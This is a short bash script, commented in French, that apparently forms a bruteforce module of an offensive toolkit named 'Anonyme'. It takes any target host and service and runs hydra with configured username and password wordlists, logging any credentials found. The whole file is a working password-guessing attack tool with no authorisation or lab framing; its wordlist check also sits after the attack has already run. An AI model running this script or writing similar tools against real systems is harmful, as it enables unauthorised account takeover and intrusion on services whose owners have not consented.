#!/bin/bash
# brute_login.sh - Module de bruteforce configurable
# Auteur : Ros-cpy | Projet : Anonyme

source core/utils.sh
load_config "brute_login"

check_dependencies hydra

TARGET="$1"
SERVICE="$2"
WORDLIST="$CONFIG_DIR/wordlists/${CONFIG[brute_wordlist]}"
USERLIST="$CONFIG_DIR/userlists/${CONFIG[brute_userlist]}"
LOGFILE="$LOG_DIR/brute_login_$(date +%s).log"

if [[ -z "$TARGET" || -z "$SERVICE" ]]; then
    echo_error "Usage: brute_login.sh <target> <service>"
    exit 1
fi

echo_info "Lancement de bruteforce sur $SERVICE@$TARGET"
echo_info "Utilisateurs: $(basename "$USERLIST") | Mots de passe: $(basename "$WORDLIST")"

hydra -L "$USERLIST" -P "$WORDLIST" "$TARGET" "$SERVICE" -o "$LOGFILE"

if [[ $? -eq 0 ]]; then
    echo_success "Bruteforce terminé. Résultats enregistrés dans $LOGFILE"
else
    echo_warn "Hydra a échoué ou n’a rien trouvé. Vérifiez les paramètres."
fi

WORDLIST="$CONFIG_DIR/wordlists/${CONFIG[brute_wordlist]}"
if [[ ! -f "$WORDLIST" ]]; then
  echo_error "Wordlist introuvable : $WORDLIST"
  exit 1
fi
